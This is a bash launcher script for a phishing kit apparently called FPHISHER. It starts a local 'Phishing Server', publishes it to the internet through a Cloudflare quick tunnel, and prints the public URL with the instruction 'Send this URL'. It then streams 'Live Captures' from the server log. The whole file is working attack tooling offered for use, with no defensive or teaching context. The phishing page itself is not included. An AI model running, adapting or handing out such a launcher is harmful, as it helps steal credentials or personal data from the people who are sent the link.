#!/bin/bash
GREEN='\033[1;32m'; CYAN='\033[1;36m'; YELLOW='\033[1;33m'; RED='\033[1;31m'; NC='\033[0m'
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; cd "$DIR"
clear
echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}       FPHISHER - PURE TRAP${NC}"
echo -e "${GREEN}========================================${NC}"
pkill -f "python server.py" 2>/dev/null
pkill -f "cloudflared tunnel --url http://127.0.0.1:7400" 2>/dev/null
sleep 1
> server.log; > tunnel.log
echo -e "${CYAN}[*] Starting Phishing Server on port 7400...${NC}"
python server.py > server.log 2>&1 & sleep 3
if ! curl -s -o /dev/null -w "%{http_code}" "http://127.0.0.1:7400" | grep -q "200"; then
    echo -e "${RED}[!] Server failed to start. Log:${NC}"; cat server.log; exit 1
fi
echo -e "${CYAN}[*] Starting Cloudflare tunnel...${NC}"
nohup cloudflared tunnel --url http://127.0.0.1:7400 > tunnel.log 2>&1 &
URL=""
for i in {1..30}; do
    URL=$(grep -o 'https://[a-zA-Z0-9.-]*\.trycloudflare\.com' tunnel.log | head -n 1)
    [ -n "$URL" ] && break
    sleep 1
done
if [ -z "$URL" ]; then echo -e "${RED}[!] Tunnel failed.${NC}"; cat tunnel.log; exit 1; fi
clear
echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}       FPHISHER IS LIVE${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "${CYAN}  Send this URL: ${YELLOW}$URL${NC}"
echo -e "${RED}  (Press CTRL+C to stop)${NC}"
cleanup() { echo -e "\n${RED}[*] Stopping...${NC}"; pkill -f "python server.py"; pkill -f "cloudflared tunnel --url http://127.0.0.1:7400"; exit 0; }
trap cleanup SIGINT
echo -e "\n--- Live Captures Will Appear Below ---\n"; tail -f server.log
